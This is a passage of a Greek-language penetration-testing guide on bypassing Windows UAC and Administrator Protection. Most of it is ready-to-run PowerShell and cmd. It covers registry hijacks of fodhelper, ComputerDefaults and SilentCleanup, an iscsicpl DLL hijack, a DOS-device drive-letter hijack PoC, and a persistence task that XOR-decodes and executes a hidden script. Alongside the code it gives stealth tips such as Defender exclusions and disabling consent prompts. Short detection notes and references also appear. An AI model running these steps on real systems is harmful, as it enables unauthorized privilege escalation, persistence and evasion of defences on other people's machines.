Στο κλασικό UAC, το υπογεγραμμένο UIAccess `QuickAssist.exe` μπορεί να εκκινηθεί χωρίς προτροπή συναίνεσης, ακόμη και με τη ρύθμιση **Να ειδοποιείται πάντα**. Ο loader του WebView2 δέχεται την παράκαμψη `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder` ανά χρήστη, με μια τιμή συμβολοσειράς `QuickAssist.exe` που δείχνει στον επιλεγμένο φάκελο. Αν αυτός ο φάκελος περιέχει ένα DLL εισβολέα στη θέση `EBWebView\x64\EmbeddedBrowserWebView.dll` (ή `x86` για έκδοση 32 bit), το DLL φορτώνεται μέσα στη διεργασία UIAccess υψηλής ακεραιότητας. Αυτό **δεν είναι ακόμη διακριτικό διαχειριστή**: για να αποκτήσετε δικαιώματα διαχειριστή, μεταβείτε σε μια υπάρχουσα διεργασία υψηλής ακεραιότητας με παράθυρο στην ίδια επιφάνεια εργασίας ή εκκινήστε μια προσβάσιμη εργασία με ανύψωση δικαιωμάτων που δημιουργεί τέτοια διεργασία, χρησιμοποιώντας τη [ροή εργασίας UIAccess με άγκιστρο παραθύρου/λαβή διεργασίας](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape).<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Το αρχικό PoC περιλαμβάνει το DLL του WebView2 και τον πόρο έκδοσης, γράφει την προσωρινή παράκαμψη, εκκινεί το `ms-quick-assist:` και στη συνέχεια αφαιρεί τα ίχνη του. Δημιουργήστε το PoC και το δείγμα DLL του και, στη συνέχεια, δοκιμάστε τα από μια διαδραστική περίοδο λειτουργίας πελάτη με εγκατεστημένα τα Quick Assist και WebView2· η μέθοδος **81** στο UACME είναι μια ακόμη υλοποίηση. Μην θεωρείτε δεδομένο ότι αυτό λειτουργεί σε τρέχουσες εκδόσεις του **Administrator Protection** : η Microsoft άλλαξε τις εκκινήσεις UIAccess ώστε να χρησιμοποιούν ένα φιλτραρισμένο διακριτικό shadow-admin, καταργώντας την προϋπόθεση κοινόχρηστου προφίλ χρήστη για αυτήν την παράκαμψη του loader.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>Παράκαμψη UAC – fodhelper.exe (παραβίαση μητρώου)

Το έμπιστο δυαδικό αρχείο `fodhelper.exe` εκκινείται αυτόματα με αυξημένα δικαιώματα στις σύγχρονες εκδόσεις των Windows. Κατά την εκκίνησή του, αναζητά την παρακάτω διαδρομή μητρώου ανά χρήστη χωρίς να επικυρώνει το ρήμα `DelegateExecute`. Η τοποθέτηση μιας εντολής εκεί επιτρέπει σε μια διεργασία με μεσαίο επίπεδο ακεραιότητας (ο χρήστης είναι μέλος της ομάδας Administrators) να εκκινήσει μια διεργασία με υψηλό επίπεδο ακεραιότητας χωρίς προτροπή UAC.

Διαδρομή μητρώου που αναζητά το fodhelper:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>Βήματα PowerShell (ορίστε το payload σας και έπειτα ενεργοποιήστε το)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- Λειτουργεί όταν ο τρέχων χρήστης είναι μέλος της ομάδας Administrators και το επίπεδο UAC είναι το προεπιλεγμένο/ελαστικό (όχι Always Notify με πρόσθετους περιορισμούς).
- Χρησιμοποιήστε τη διαδρομή `sysnative` για να εκκινήσετε PowerShell 64 bit από διεργασία 32 bit σε Windows 64 bit.
- Το payload μπορεί να είναι οποιαδήποτε εντολή (PowerShell, cmd ή διαδρομή EXE). Για διακριτικότητα, αποφύγετε διεπαφές χρήστη που εμφανίζουν προτροπές.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>Ενεργοποίηση μέσω του `ComputerDefaults.exe` για τον ίδιο χειριστή `ms-settings`

Το `ComputerDefaults.exe` επιλύει την ίδια συσχέτιση `ms-settings\Shell\Open\command` ανά χρήστη με το `fodhelper.exe`.<sup>[[13]](#references)[[14]](#references)</sup> Αφού ορίσετε την προεπιλεγμένη εντολή και την κενή τιμή `DelegateExecute` παραπάνω, χρησιμοποιήστε το `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` ως εναλλακτικό τρόπο ενεργοποίησης· μην επαναλάβετε τη ρύθμιση του μητρώου.<sup>[[13]](#references)[[14]](#references)</sup> Οι προϋποθέσεις για διαχειριστή με μεσαίο επίπεδο ακεραιότητας και για την πολιτική UAC που αναφέρονται παραπάνω στις σημειώσεις του `fodhelper.exe` εξακολουθούν να ισχύουν.<sup>[[2]](#references)[[3]](#references)</sup> Το UACME καταγράφει αυτή την τεχνική ενεργοποίησης από τα Windows 10 RS4 (έκδοση 17134), επομένως επαληθεύστε τη στη συγκεκριμένη έκδοση-στόχο.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>Παραλλαγή παραβίασης CurVer/επέκτασης (μόνο HKCU)

Πρόσφατα δείγματα που καταχρώνται το `fodhelper.exe` αποφεύγουν το `DelegateExecute` και, αντί γι' αυτό, **ανακατευθύνουν το ProgID `ms-settings`** μέσω της τιμής `CurVer` ανά χρήστη. Το δυαδικό αρχείο που εκκινείται αυτόματα με αυξημένα δικαιώματα εξακολουθεί να επιλύει τον χειριστή κάτω από το `HKCU`, επομένως δεν απαιτείται διακριτικό διαχειριστή για την τοποθέτηση των κλειδιών:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

Αφού αποκτήσει αυξημένα δικαιώματα, το κακόβουλο λογισμικό συχνά **απενεργοποιεί τις μελλοντικές προτροπές** ορίζοντας το `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` σε `0` και στη συνέχεια εφαρμόζει πρόσθετες τεχνικές αποφυγής άμυνας (π.χ. `Add-MpPreference -ExclusionPath C:\ProgramData`) και δημιουργεί ξανά μηχανισμούς μονιμότητας για εκτέλεση με υψηλό επίπεδο ακεραιότητας. Μια τυπική εργασία μονιμότητας αποθηκεύει στον δίσκο ένα **κρυπτογραφημένο με XOR σενάριο PowerShell** και το αποκωδικοποιεί/εκτελεί στη μνήμη κάθε ώρα:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

Αυτή η παραλλαγή εξακολουθεί να καθαρίζει το πρόγραμμα λήψης και να αφήνει μόνο τα φορτία που έχουν τοποθετηθεί, με αποτέλεσμα ο εντοπισμός να βασίζεται στην παρακολούθηση της **παραβίασης του `CurVer`**, της παραποίησης του `ConsentPromptBehaviorAdmin`, της δημιουργίας εξαιρέσεων του Defender ή προγραμματισμένων εργασιών που αποκρυπτογραφούν σενάρια PowerShell στη μνήμη.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>Παράκαμψη UAC μέσω της εργασίας `SilentCleanup` (`HKCU\Environment\windir`)

Το `SilentCleanup` εκκινεί το `cleanmgr.exe` με τα υψηλότερα δικαιώματα και επεκτείνει το `%windir%` από το περιβάλλον χρήστη. Αν ελέγχετε το `HKCU\Environment\windir`, μπορείτε να ανακατευθύνετε αυτή την επέκταση σε μια αυθαίρετη εντολή και να αποκτήσετε υψηλό επίπεδο ακεραιότητας χωρίς παράθυρο διαλόγου συναίνεσης.<sup>[[8]](#references)</sup> Αξίζει ακόμη να δοκιμάσετε αυτή τη μέθοδο σε πρόσφατες εκδόσεις, επειδή το UACME εξακολουθεί να περιλαμβάνει την τεχνική και οι πρόσφατες αναφορές προβλημάτων δείχνουν ότι στα Windows 11 24H2 ίσως απαιτούνται μόνο μικρές προσαρμογές στα εισαγωγικά.<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

Αν η εργασία περικλείει τη διαδρομή σε εισαγωγικά σε αυτή την έκδοση, δοκιμάστε ξανά με payload που τελειώνει σε εισαγωγικό (για παράδειγμα `cmd.exe"`). Μετά τη δοκιμή, καθαρίζετε πάντα το `HKCU\Environment\windir`.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>Περισσότερες παρακάμψεις UAC

Πολλές κλασικές παρακάμψεις του UAC που εκμεταλλεύονται ροές εργασίας του περιβάλλοντος εργασίας, αντικείμενα COM ή αλληλεπίδραση με την επιφάνεια εργασίας απαιτούν μια **πλήρη διαδραστική συνεδρία** με το θύμα· ένα συνηθισμένο κέλυφος `nc.exe` ή μια υπηρεσία που εκτελείται στη **Συνεδρία 0** συχνά δεν αρκεί.

Συχνά μπορείτε να το αντιμετωπίσετε χρησιμοποιώντας μια συνεδρία **meterpreter** . Μεταβείτε σε μια **διεργασία** που έχει τιμή **Session** ίση με **1**:

![Ορίστε το ms-settings σε μια προσαρμοσμένη επέκταση (.thm) και αντιστοιχίστε αυτή την επέκταση στο ωφέλιμο φορτίο μας - Περισσότερες παρακάμψεις UAC: Μπορείτε να το πετύχετε χρησιμοποιώντας μια συνεδρία meterpreter. Μεταβείτε σε μια διεργασία που έχει Session...](<../../images/image (863).png>)

(_explorer.exe_ θα πρέπει να λειτουργεί)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>Παράκαμψη UAC με γραφικό περιβάλλον

Αν έχετε πρόσβαση σε **γραφικό περιβάλλον, μπορείτε απλώς να αποδεχτείτε το μήνυμα UAC** όταν εμφανιστεί· δεν χρειάζεστε πραγματικά κάποια τεχνική παράκαμψη. Επομένως, συχνά αρκεί να αποκτήσετε μια συνεδρία γραφικού περιβάλλοντος για να παρακάμψετε την πρακτική δυσκολία που επιφέρει το UAC.

Επιπλέον, αν αποκτήσετε μια συνεδρία γραφικού περιβάλλοντος που χρησιμοποιούσε κάποιος (ενδεχομένως μέσω RDP), υπάρχουν **ορισμένα εργαλεία που εκτελούνται ως διαχειριστής** , από τα οποία μπορείτε να **εκτελέσετε** , για παράδειγμα, ένα **cmd** απευθείας **ως διαχειριστής** χωρίς να εμφανιστεί ξανά μήνυμα του UAC, όπως με το [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). Αυτό μπορεί να είναι λίγο πιο **διακριτικό**.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>Θορυβώδης παράκαμψη UAC με ωμή βία

Αν ο θόρυβος είναι αποδεκτός, ένα εργαλείο όπως το [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) μπορεί να ζητά επανειλημμένα ανύψωση δικαιωμάτων μέχρι να την αποδεχτεί ο χρήστης.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>Η δική σας παράκαμψη - Βασική μεθοδολογία παράκαμψης UAC

Αν ρίξετε μια ματιά στο **UACME** , θα διαπιστώσετε ότι **πολλές παρακάμψεις UAC εκμεταλλεύονται την παραβίαση DLL** (συχνά κάνοντας ένα ανυψωμένο δυαδικό αρχείο να φορτώσει ένα DLL που ελέγχεται από τον εισβολέα από μια διαδρομή με δικαίωμα εγγραφής). [Διαβάστε αυτό για να μάθετε πώς να εντοπίζετε ευπάθειες παραβίασης DLL](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. Βρείτε ένα δυαδικό αρχείο που **ανυψώνει αυτόματα τα δικαιώματά του** (ελέγξτε ότι, όταν εκτελείται, λειτουργεί σε υψηλό επίπεδο ακεραιότητας).
2. Με το procmon, εντοπίστε συμβάντα "**NAME NOT FOUND**" που μπορεί να είναι ευάλωτα σε **παραβίαση DLL**.
3. Πιθανότατα θα χρειαστεί να **γράψετε** το DLL σε κάποιες **προστατευμένες διαδρομές** (όπως η C:\Windows\System32), όπου δεν έχετε δικαιώματα εγγραφής. Μπορείτε να το παρακάμψετε αυτό χρησιμοποιώντας:
   1. **wusa.exe**: Windows 7, 8 και 8.1. Επιτρέπει την εξαγωγή του περιεχομένου ενός αρχείου CAB σε προστατευμένες διαδρομές (επειδή αυτό το εργαλείο εκτελείται με υψηλό επίπεδο ακεραιότητας).
   2. **IFileOperation**: Windows 10.
4. Προετοιμάστε ένα **σενάριο** για να αντιγράψετε το DLL σας στην προστατευμένη διαδρομή και να εκτελέσετε το ευάλωτο δυαδικό αρχείο που ανυψώνει αυτόματα τα δικαιώματά του.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>Μια άλλη τεχνική παράκαμψης UAC

Συνίσταται στο να παρακολουθείτε αν ένα **δυαδικό αρχείο με αυτόματη ανύψωση δικαιωμάτων** επιχειρεί να **διαβάσει** από το **μητρώο** το **όνομα/διαδρομή** ενός **δυαδικού αρχείου** ή μιας **εντολής** προς **εκτέλεση** (αυτό έχει μεγαλύτερο ενδιαφέρον αν το δυαδικό αρχείο αναζητά αυτές τις πληροφορίες μέσα στο **HKCU**).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>Παράκαμψη UAC μέσω `SysWOW64\iscsicpl.exe` + παραβίαση DLL από το `PATH` του χρήστη

Το 32-bit `C:\Windows\SysWOW64\iscsicpl.exe` είναι ένα **δυαδικό αρχείο με αυτόματη ανύψωση δικαιωμάτων** που μπορεί να γίνει αντικείμενο εκμετάλλευσης ώστε να φορτώσει το `iscsiexe.dll` βάσει της σειράς αναζήτησης. Αν μπορείτε να τοποθετήσετε ένα κακόβουλο `iscsiexe.dll` μέσα σε έναν **φάκελο με δικαίωμα εγγραφής από τον χρήστη** και στη συνέχεια να τροποποιήσετε το `PATH` του τρέχοντος χρήστη (για παράδειγμα μέσω του `HKCU\Environment\Path`), ώστε να γίνεται αναζήτηση σε αυτόν τον φάκελο, τα Windows ενδέχεται να φορτώσουν το DLL του εισβολέα μέσα στην ανυψωμένη διεργασία `iscsicpl.exe` **χωρίς να εμφανίσουν μήνυμα UAC**.<sup>[[1]](#references)[[6]](#references)</sup>

Πρακτικές σημειώσεις:
- Αυτό είναι χρήσιμο όταν ο τρέχων χρήστης ανήκει στην ομάδα **Administrators** , αλλά εκτελείται με **Μεσαίο επίπεδο ακεραιότητας** λόγω του UAC.
- Το αντίγραφο του **SysWOW64** είναι το σχετικό για αυτήν την παράκαμψη. Αντιμετωπίστε το αντίγραφο του **System32** ως ξεχωριστό δυαδικό αρχείο και επαληθεύστε τη συμπεριφορά ανεξάρτητα.
- Η τεχνική συνδυάζει την **αυτόματη ανύψωση δικαιωμάτων** και την **παραβίαση της σειράς αναζήτησης DLL**, επομένως η ίδια ροή εργασίας του ProcMon που χρησιμοποιείται για άλλες παρακάμψεις του UAC είναι χρήσιμη για την επαλήθευση της φόρτωσης της DLL που λείπει.

Ελάχιστη ροή:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Ιδέες για ανίχνευση:
- Δημιουργήστε ειδοποίηση για την εντολή `reg add` ή εγγραφές στο μητρώο στο `HKCU\Environment\Path` που ακολουθούνται αμέσως από την εκτέλεση του `C:\Windows\SysWOW64\iscsicpl.exe`.
- Αναζητήστε το `iscsiexe.dll` σε θέσεις **που ελέγχονται από τον χρήστη** , όπως το `%TEMP%` ή το `%LOCALAPPDATA%\Microsoft\WindowsApps`.
- Συσχετίστε τις εκκινήσεις του `iscsicpl.exe` με μη αναμενόμενες θυγατρικές διεργασίες ή φορτώσεις DLL από καταλόγους εκτός των κανονικών καταλόγων των Windows.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>Νεότερη έρευνα που αξίζει να εξεταστεί ξεχωριστά

Ορισμένες αλυσίδες μετά το 2024 δεν μοιάζουν πλέον με τις κλασικές παραβιάσεις του μητρώου `HKCU\Software\Classes`. Για παράδειγμα, η δηλητηρίαση της cache περιβάλλοντος ενεργοποίησης μπορεί να συνδυάσει μια **αναχαρτογράφηση μονάδας δίσκου** και **ανακατεύθυνση DLL** , ώστε να επιτευχθεί μετάβαση από μεσαίο σε υψηλό επίπεδο ακεραιότητας μέσω αξιόπιστων στοιχείων διεπαφής χρήστη ή δυαδικών αρχείων αυτόματης ανύψωσης, όπως το `ctfmon.exe`, και μεταγενέστερων στόχων, όπως το `fodhelper.exe`. Αντί να αναπαραγάγετε εδώ το εκτενές PoC, δείτε τα συνοπτικά παραδείγματα ωφέλιμου φορτίου στο:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Παραβίαση γράμματος μονάδας δίσκου μέσω αντιστοίχισης συσκευών DOS ανά περίοδο σύνδεσης για την Προστασία διαχειριστή (έκδοση προεπισκόπησης)

> [!NOTE]
> Από τον Αύγουστο του 2026, η Microsoft εξακολουθεί να περιγράφει την Προστασία διαχειριστή ως **έκδοση προεπισκόπησης για Insiders**: η διάθεση του Οκτωβρίου 2025 ανακλήθηκε και έχει προγραμματιστεί για μεταγενέστερη ημερομηνία. Πριν δοκιμάσετε αυτές τις αλυσίδες, επιβεβαιώστε ότι η **Λειτουργία έγκρισης διαχειριστή με προστασία διαχειριστή** είναι όντως ενεργοποιημένη και ότι η συσκευή έχει επανεκκινηθεί· η απλή ένδειξη έκδοσης 25H2 σε μια τυπική εγκατάσταση δεν αποδεικνύει ότι η δυνατότητα είναι ενεργή.<sup>[[10]](#references)</sup>

Για την πλήρη επιφάνεια επίθεσης `RAiLaunchAdminProcess` / UIAccess στις δοκιμαστικές εκδόσεις των Windows 11 25H2, δείτε την ειδική σελίδα:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

Η «Προστασία διαχειριστή» των Windows 11 25H2 χρησιμοποιεί διακριτικά σκιωδών διαχειριστών με αντιστοιχίσεις `\Sessions\0\DosDevices/<LUID>` ανά περίοδο σύνδεσης. Ο κατάλογος δημιουργείται τεμπέλικα από το `SeGetTokenDeviceMap` κατά την πρώτη επίλυση του `\??`. Αν ο εισβολέας προσποιηθεί τον σκιώδη διαχειριστή μόνο στο επίπεδο **SecurityIdentification**, ο κατάλογος δημιουργείται με **κάτοχο** τον εισβολέα (κληρονομεί το `CREATOR OWNER`), επιτρέποντας συνδέσμους γραμμάτων μονάδας δίσκου που έχουν προτεραιότητα έναντι του `\GLOBAL??`.<sup>[[7]](#references)</sup>

**Βήματα:**

1. Από μια συνεδρία με χαμηλά δικαιώματα, καλέστε το `RAiProcessRunOnce` για να εκκινήσετε ένα σκιώδες διαχειριστικό `runonce.exe` χωρίς προτροπή.
2. Αντιγράψτε το κύριο διακριτικό του σε διακριτικό **ταυτοποίησης** και προσποιηθείτε ότι είστε αυτό κατά το άνοιγμα του `\??`, ώστε να επιβάλετε τη δημιουργία του `\Sessions\0\DosDevices/<LUID>` με ιδιοκτησία του εισβολέα.
3. Δημιουργήστε εκεί έναν συμβολικό σύνδεσμο `C:` που δείχνει σε χώρο αποθήκευσης ελεγχόμενο από τον εισβολέα· οι επόμενες προσβάσεις στο σύστημα αρχείων της συγκεκριμένης συνεδρίας θα επιλύουν το `C:` στη διαδρομή του εισβολέα, επιτρέποντας την παραβίαση DLL ή αρχείων χωρίς προτροπή.

**PoC PowerShell (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

Σε δοκιμαστικούς κεντρικούς υπολογιστές, η Προστασία διαχειριστή καταγράφει τις εγκρίσεις και τις αποτυχίες ως συμβάντα ETW **15031** και **15032** στην υπηρεσία παροχής `Microsoft-Windows-LUA`. Τα συμβάντα περιλαμβάνουν το SID του αιτούντος, τη διαδρομή της εφαρμογής, την έκβαση, τον διαχειριζόμενο λογαριασμό διαχειριστή και τη μέθοδο ελέγχου ταυτότητας, επομένως οι επαναλαμβανόμενες απόπειρες εκμετάλλευσης ή οι αποτυχημένοι χειρισμοί του UI δεν περνούν απαρατήρητοι.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>Προώθηση εισόδου από την ασφαλή επιφάνεια εργασίας μέσω εγγράψιμης κοινόχρηστης μνήμης τύπου ring

Ένας βοηθητικός μηχανισμός της ασφαλούς επιφάνειας εργασίας μπορεί να υπονομεύσει το μήνυμα UAC, αν ένας χρήστης μεσαίου επιπέδου ακεραιότητας μπορεί να γράψει στο IPC εισόδου του. Στη σχεδίαση του Steam που αναφέρθηκε, το `IClientSecureDesktop::BStartStreaming` εκκινεί το `secure_desktop_capture.exe` ως SYSTEM στο `winsta0\winlogon`. Εκθέτει το `Global\SecureDesktopInput_mem-IPCWrapper` με δικαιώματα πρόσβασης χρήστη `GENERIC_ALL`· ο βοηθητικός μηχανισμός καταναλώνει τις εγγραφές του ring και καλεί το `SendInput` στην ασφαλή επιφάνεια εργασίας. Αυτό διαφέρει από το UIAccess ή την αλλαγή του `PromptOnSecureDesktop`: η είσοδος προωθείται από μια διεργασία που εκτελείται ήδη εκεί. Δείτε την [εκκίνηση του IPC υπηρεσίας](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc) για το πώς ο πελάτης φτάνει σε αυτόν τον χειριστή. <sup>[[15]](#references)[[16]](#references)</sup>

Το ring έχει 128 θέσεις των 173 byte. Οι μετρητές εγγραφής και ανάγνωσης βρίσκονται στις διευθύνσεις `0x414` και `0x418`, ενώ η θέση `N` βρίσκεται στη διεύθυνση `0x41c + 173*N`. Ορίστε το πρώτο byte της θέσης σε `0` για απλό κείμενο, αντιγράψτε αμέσως μετά ένα Windows `INPUT` 40 byte και, στη συνέχεια, αυξήστε τον μετρητή εγγραφής. Για έναν διαχειριστή μεσαίου επιπέδου ακεραιότητας που αντιμετωπίζει μήνυμα συναίνεσης, ένα πάτημα και κατόπιν απελευθέρωση του πλήκτρου `Y` μπορεί να ενεργοποιήσει το καταφατικό στοιχείο ελέγχου UAC, αφού εκκινηθεί ένα εκτελέσιμο που ζητά ανύψωση δικαιωμάτων· δεν μπορεί να απαντήσει σε μήνυμα διαπιστευτηρίων τυπικού χρήστη. **Η πύλη συναίνεσης εξακολουθεί να έχει σημασία**: ο βοηθητικός μηχανισμός προωθεί την είσοδο μόνο αφού ο χρήστης εγκρίνει το μήνυμα `InputEnabled` για την τρέχουσα περίοδο εξουσιοδότησης των 90 ημερών. Μια αντιστοίχιση με δικαιώματα ανάγνωσης/εγγραφής από μόνη της δεν αποδεικνύει ότι η είσοδος φτάνει στο μήνυμα· συγκρίνετε τον μετρητή ανάγνωσης πριν και μετά από μια ελεγχόμενη δοκιμή. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Τεκμηρίωση Microsoft – Πώς λειτουργεί ο Έλεγχος λογαριασμού χρήστη](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – Συλλογή τεχνικών παράκαμψης UAC](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – Εργαλείο ελέγχου συμβατότητας και εκκίνησης για παράκαμψη UAC](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – Η KONNI υιοθετεί την τεχνητή νοημοσύνη για τη δημιουργία κερκόπορτων PowerShell](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – Επιχείρηση TrueChaos: Εκμετάλλευση ευπάθειας 0-day εναντίον κυβερνητικών στόχων στη Νοτιοανατολική Ασία](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – Παράκαμψη της Προστασίας διαχειριστή των Windows](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – Παράκαμψη UAC με την εργασία SilentCleanup](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – Παρακάμψεις UnifiedConsent, TabTip και Narrator Always Notify](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – Προστασία διαχειριστή](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – Κλήση τοπικών διακομιστών RPC των Windows από .NET](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – Η HoneyMyte ενισχύει το CoolClient με ένα υπογεγραμμένο rootkit πυρήνα των Windows](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: Ένας πλήρως μη ανιχνεύσιμος δούρειος ίππος για Windows, σχεδιασμένος για κατασκοπεία, κλοπή και τρομοκράτηση](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – Γυρίζοντας τη βαλβίδα](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – PoC για το «Γυρίζοντας τη βαλβίδα»](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [Αρχικό PoC παράκαμψης UAC του QuickAssist](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Πολιτική BrowserExecutableFolder του Microsoft Edge WebView2](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – Παράκαμψη της προστασίας διαχειριστή μέσω κατάχρησης της πρόσβασης UI](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
